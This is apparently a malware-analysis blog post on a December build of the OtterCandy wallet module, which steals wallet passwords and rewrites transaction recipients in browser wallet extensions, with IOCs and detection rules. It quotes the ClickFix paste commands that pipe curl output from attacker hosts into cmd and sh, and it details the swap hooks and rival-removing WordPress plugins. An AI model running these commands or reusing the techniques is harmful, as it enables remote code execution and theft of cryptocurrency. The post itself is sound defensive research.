---
title: "OtterCandy's wallet module learned to change who you are paying"
date: 2026-12-17
draft: false
slug: "ottercandy-wallet-module-swaps-recipients"
description: "The December build of the OtterCandy wallet module, served by team1's panel, still takes the wallet password at unlock. It can now also rewrite the recipient of EVM, Solana and TRON transactions inside MetaMask, Rabby, Trust Wallet, Binance Wallet, Phantom and TronLink before the wallet shows them for approval. Plus the collector's new name, and the WordPress plugins and Polygon contract on the ClickFix side."
tldr: "`mco_104.js`, uploaded on 4 December with a team1 chain, reports to `13.140.43[.]237:5000`, team1's server from 6 November to 11 December. Next to the password hook it can now inject `txSwapCode()`, which wraps the wallet's `chrome.runtime` message listeners and replaces the destination of native and ERC-20 sends, Solana System transfers and TRON transfers with an operator address, then posts the theft to `/api/mmc/txalert`. In this copy the three addresses are empty, so the swap is off for this victim. Binance Wallet joins the target list and every request now carries an `x-mmc-token`. The collector is now VantageSync 1.0.8. On the WordPress side, the plugins that carry the ClickFix overlay lock plugin installs and remove rival injectors, and the overlay's panel address has moved through 92 hosts in 136 updates on one Polygon contract since June."
iocs: "/iocs/ottercandy-wallet-module-swaps-recipients.csv"
---

> **Updated 25 December 2026.** On 11 December team1's contract moved to `85.208.158[.]200:5000`. The first version said the key still returned `13.140.43[.]237`; I had not re-read the contract the day I published.

> **Updated 18 December 2026.** The first version counted 63 panel domains from daily samples of the contract's state. Its event log has 136 updates and 92 hosts; the daily samples missed every domain that came and went within a day. The numbers below are from the log.

Two weeks ago I went through the OtterCandy wallet module from the 21 October chain, the one that patches wallet extensions inside Chrome's service worker cache so that every unlock posts the password ([post](/2026/ottercandy-polygon-address-book/#the-wallet-module)). On 4 December boredchilada2 uploaded another full chain to MalwareBazaar, this time from the ClickFix route, and its wallet module is a newer build. It does everything the old one did, and it can also change the recipient of a transaction inside the wallet before the user is asked to approve it.

What is already public, so it isn't repeated here:

- That the operator buys ClickFix traffic from ErrTraffic, a kit sold as a service, on compromised WordPress sites, and that the route leads into team1's contract: [Newton Paul](https://newtonpaul.com/blog/dprk-contagious-interview-polygon-loader/) (29 October), who also first found the team contracts and their funding.
- The staging hosts `updpkg[.]net` and `dist-cdn[.]net`, builds 1.5.13 to 1.5.18 and the macOS ClickFix chain: [Security Alliance](https://radar.securityalliance.org/tracing-contagious-interviews-git-and-clickfix-attacks-to-the-same-ottercandy-infrastructure/) (December).
- The Git clean filter delivery: [NTT Security](https://jp.security.ntt/insights_resources/tech_blog/waterplum_git_clean_en) (25 November).

None of them covers the wallet module, which is what this post is mostly about.

## How it was analysed

The same way as before: nothing was run. `mco_104.js` is wrapped in a 32-byte XOR key stored in the file itself; I decrypted it in Python and read the result. The loader was taken apart with my own Babel passes, the PHP and batch files read as text, the collector's binaries as strings and imports. The Polygon values were read from public nodes, including old values from archive state. No operator host was contacted.

## Where it comes from

The batch is a Windows and a Linux/macOS ClickFix chain for campaign `f4683ebb`. The command the victim is asked to paste is short:

```
cmd /c "curl.exe -fsSL https://updpkg[.]net/w/f4683ebb || curl.exe -fsSL https://dist-cdn[.]net/w/f4683ebb" | cmd /q
(curl -fsSL https://updpkg[.]net/f4683ebb || curl -fsSL https://dist-cdn[.]net/f4683ebb) | sh
```

The Windows script relaunches itself hidden through a VBS file, puts a portable Node.js 24.11.0 in `%LOCALAPPDATA%\rt\n` when there is no usable `node`, fetches `d.js` and starts it with `--source=LK`, the campaign tag that ends up in `%LOCALAPPDATA%\WinSvcCache\source`. `d.js` is the usual dropper with the resolver embedded as a string. The resolver asks Polygon contract `0x4917f0F4…8b76` for key `b9f494d3657202f17485afe7292e2aa`, which is team1, with session `172c692dd8ca26cc` and the fallback `hxxps://kkhf7a.s[.]gy/172c692dd8ca26cc`. When the chain was uploaded that key returned `13.140.43[.]237:5000`, the server hard-coded in `mco_104.js`. On 11 December team1 moved to `85.208.158[.]200:5000`; the [live page](/deaddrops/#polygon) follows it.

## What changed in the wallet module

| | October build (client 309, team3) | December build (client 104, team1) |
| --- | --- | --- |
| Wallets | MetaMask, Rabby, Trust Wallet, Phantom, TronLink | the same plus Binance Wallet (`cadiboklkpojfamcoggejbbdjcoiljjk`) |
| Password hook | `fetch` to `/api/mmc/report` | the same, now with `x-mmc-token`, `x-mmc-nonce` and `x-mmc-ts` headers |
| Transactions | not touched | recipient swap for EVM, Solana and TRON, reported to `/api/mmc/txalert` |
| Heartbeat | step and status | also lists which wallets have the password hook and which the swap |
| Linux | `pkill` | reads `/proc/*/cmdline` to find and kill the browser |

The panel generates this file per victim: the client number, the server, the token and the swap addresses are constants at the top. In this copy the three addresses are empty strings, so for client 104 the swap is never injected. The code path is complete, though, and the heartbeat already reports `txHooks`, so it is a setting on the panel, not a feature waiting to be written.

## The swap

When the module patches an extension script for the password, it also prepends `txSwapCode()`, a block that replaces the extension's own `chrome.runtime.onMessage.addListener` and `chrome.runtime.onConnect.addListener` with wrappers. Every message the extension's background receives, from its popup, its content script or a dApp, passes through the swap function first and then goes to the real handler. What the swap function does depends on the wallet:

- **EVM** (MetaMask, Rabby, Trust Wallet, Binance Wallet). On `eth_sendTransaction`, if the data starts with `0xa9059cbb`, an ERC-20 `transfer`, it rewrites the recipient inside the data and keeps the amount. Every other `eth_sendTransaction` gets its `to` replaced, so a contract call, a swap through a router for instance, sends its value to the operator and does nothing else. Signature requests such as typed-data permits are not touched.
- **Solana** (Phantom). On `signTransaction`, `signAndSendTransaction` and their `sol_` and batch forms, it decodes the transaction from base64 or base58, walks the message (legacy or versioned), finds a System Program transfer and overwrites the destination account. Anything else, SPL token transfers included, is only reported, as `solana-nosys`.
- **TRON** (TronLink). On `tron_sendTransaction`, `tron_sendTrx` and `tron_sign` it replaces `to` or `to_address`. On `triggerSmartContract` it replaces the first parameter of type `address`, which for a TRC-20 `transfer` is the recipient.

Each swap is followed by a POST to `/api/mmc/txalert` with the victim's id, host, browser, profile and wallet, the operator address, the amount and the chain.

Because the change is made before the wallet's own handler builds the request, the wallet's confirmation screen should show the operator's address, while the website still shows the one the user meant. That screen is the one place a victim can catch it.

## The collector is now VantageSync

`collector.zip` holds `hbsync.exe` with `hbcore.dll` and `hbscan.dll`, version 1.0.8. The manifest now reads `VantageSystems.VantageSync`, "VantageSync endpoint management agent", copyright Vantage Systems Inc., with a made-up `vantagesys.io`. It is the same collector as PrintHost.exe 1.0.5. It reads the same contract (`0xb5a3db64…89fD`, key `collector`), calls the same `/api/client/*` paths with `X-Collector-Token` (now in `hbscan.dll`) and keeps the `--contract`, `--team` and `--token` overrides. It also carries the mutex and stop-event names of the two earlier names, `PrintSpoolHost_*` and `HarborSync_*`. The agent string is `VantageSync/1.0`.

## The WordPress side

The same upload has the WordPress plugins behind the overlay: a fake LiteSpeed Cache, `lite-speed-cache-cogni`, and a must-use plugin, `cogni-mu-cleaner`. Newton Paul documented the overlay's JavaScript. The PHP around it says something about how contested these sites are:

- `cogni-mu-cleaner` describes itself as a "one-shot cleaner for surge-bridge-vox / SC drop-ins / interseq injectors". It deletes other groups' drop-ins and plugins, puts back a stock `index.php` and `wp-blog-header.php` when they are missing or truncated, and adds a script that removes rival captcha overlays from the page before showing its own.
- `upload-lock.php` is copied to `mu-plugins/0cogni-upload-lock.php`. It hides the plugin upload menus, refuses plugin upload requests, and has an admin-ajax action that sets `DISALLOW_FILE_MODS` in `wp-config.php`. Once that is set nobody can install or update plugins from the dashboard: not the next group, and not the site owner trying to clean up.
- `self-update.php` adds an admin-ajax action that accepts a new plugin zip signed with an HMAC of the site key and a timestamp, so the operator, who holds an admin login, can push updates without the plugin installer.
- The overlay's script is stored in the options table (`cogni_captcha_js`, `cogni_rival_kill_js`), not in a file.

The overlay finds its panel through Polygon contract `0xB6bC9e1D0b2fB96Ab7C47E04Cb0BE477410bC1f2` (selector `b68d1809`). Newton Paul listed it. Every change emits the old and the new address, so its logs are the panel's whole history: 136 updates between 9 June and 14 December, 92 different hosts. Most of the year the domain moves every few days. In October it moved 75 times, and `brows-check[.]codes` alone was written 25 times. The hosts are mostly `.beer` and `.info`, then `.codes`, and several imitate Cloudflare or Claude (`claudverification-id[.]beer`, `code.verification-claude-cdn[.]beer`, `cloflare-codes[.]beer`). One update set `example.com`, and one on 9 November has a base64 string appended that decodes to junk. The current host is `browser.older-codes[.]beer`. All the real ones are already on ThreatFox under `js.iclickfix`, filed one by one as they rotated. The deployer, `0xcaf2c54e…7abf`, had sent 907 transactions before it created this contract. The second contract, which holds the Apps Script and Vercel fallbacks, was deployed with the kit's placeholders (`your-app.vercel.app`, `YOUR_SCRIPT_ID`) and filled in five days later.

That contract, those plugins and that wallet belong to whoever runs the overlay, which per Newton Paul and SEAL is a rented service. Nothing here shows the DPRK operator controls them. What the operator controls starts with the command the overlay hands out.

## Detection

[crumble](https://github.com/n4uu/crumble#detection-rules) has the updates:

- the YARA rule for patched cache entries accepts the new headers and the swap hook;
- Suricata has two new rules: any request with `x-mmc-token` and `x-mmc-nonce`, and a body with `"extID"`, `"addr"` and `"chain"`;
- the collector's agent rule covers `VantageSync/`.

[Neo23x0/signature-base#445](https://github.com/Neo23x0/signature-base/pull/445) is updated the same way.

On a WordPress site, look for:

- `mu-plugins/0cogni-*.php`;
- a `DISALLOW_FILE_MODS` you didn't add;
- options named `cogni_*` or `lsc_cogni_*`.

On a machine where anyone pasted one of these commands, assume the wallet was patched. Before signing anything from it, compare the recipient on the wallet's own confirmation screen with the one you meant. Better, move the funds from a clean device.

## Indicators

| Indicator | Role |
| --- | --- |
| `hxxps://updpkg[.]net/w/f4683ebb`, `hxxps://dist-cdn[.]net/w/f4683ebb`, `/f4683ebb`, `/p/f4683ebb` | campaign `f4683ebb` staging |
| `hxxps://kkhf7a.s[.]gy/172c692dd8ca26cc` | loader fallback, session `172c692dd8ca26cc` |
| `13.140.43[.]237:5000` (`/api/mmc/report`, `/api/mmc/progress`, `/api/mmc/txalert`) | team1 panel until 11 December, wallet module |
| `85.208.158[.]200:5000` | team1 panel since 11 December |
| `0xB6bC9e1D0b2fB96Ab7C47E04Cb0BE477410bC1f2` (Polygon) | ErrTraffic panel domain contract, 92 hosts since June |
| `0xf70730A4E5b89B6C6E02EdaeD582badf6465e9D9` (Polygon) | ErrTraffic fallback config |
| `browser.older-codes[.]beer` | ErrTraffic panel on 17 December |
| `claude-flare-verification.vercel[.]app` | ErrTraffic fallback since 12 November |
| `42d73bc734e5a12da221fbcc95e1b0664dea2af8835ad884ccbd7dc7d6db1b35` | `mco_104.js` |
| `b425a48b1adf6dc764e3196762f65c6b810049897d047cec6e75986b8d019d75` | `hbsync.exe`, VantageSync 1.0.8 |

The rest, all hashes and every panel host with the block and transaction that first set it, is in the [CSV](/iocs/ottercandy-wallet-module-swaps-recipients.csv); the [live page](/deaddrops/#errtraffic) follows the contract from here.

## Sources

- Newton Paul, ["DPRK's Contagious Interview Meets ErrTraffic"](https://newtonpaul.com/blog/dprk-contagious-interview-polygon-loader/) (29 October 2026)
- Security Alliance, ["Tracing Contagious Interview's Git and ClickFix attacks to the same OtterCandy infrastructure"](https://radar.securityalliance.org/tracing-contagious-interviews-git-and-clickfix-attacks-to-the-same-ottercandy-infrastructure/) (December 2026)
- NTT Security, ["Attacks abusing Git clean filter by WaterPlum"](https://jp.security.ntt/insights_resources/tech_blog/waterplum_git_clean_en) (25 November 2026)
- Sekoia, [ErrTraffic](https://www.sekoia.com/blog/unveiling-errtraffic-inside-a-growing-clickfix-malware-distribution-framework)
- The samples: MalwareBazaar, uploaded by boredchilada2 on 4 December 2026
